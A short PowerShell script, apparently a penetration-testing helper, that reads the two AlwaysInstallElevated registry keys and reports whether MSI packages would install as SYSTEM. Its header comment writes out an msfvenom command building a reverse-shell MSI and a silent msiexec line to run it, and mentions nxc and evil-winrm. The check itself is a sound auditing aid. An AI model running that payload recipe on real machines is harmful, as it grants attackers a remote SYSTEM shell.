<#
.SYNOPSIS
    Check the AlwaysInstallElevated MSI privesc condition.
.NOTES
    Both keys must be 1. If so, any MSI runs as SYSTEM:
        msfvenom -p windows/x64/shell_reverse_tcp LHOST=a LPORT=p -f msi -o p.msi
        msiexec /quiet /qn /i p.msi
#>
[CmdletBinding()]
param()

$hklm = (Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer' -ErrorAction SilentlyContinue).AlwaysInstallElevated
$hkcu = (Get-ItemProperty 'HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer' -ErrorAction SilentlyContinue).AlwaysInstallElevated

"HKLM\...\Installer\AlwaysInstallElevated = $hklm"
"HKCU\...\Installer\AlwaysInstallElevated = $hkcu"

# F-W-01: emit to the output stream, not the host stream. Write-Host writes
# to the Information stream, which is silently dropped by nxc / evil-winrm.
if ($hklm -eq 1 -and $hkcu -eq 1) {
    "[+] AlwaysInstallElevated ENABLED - any MSI runs SYSTEM"
} elseif ($hklm -eq 1 -xor $hkcu -eq 1) {
    "[-] Only one key set; both required"
} else {
    "[-] Not exploitable"
}
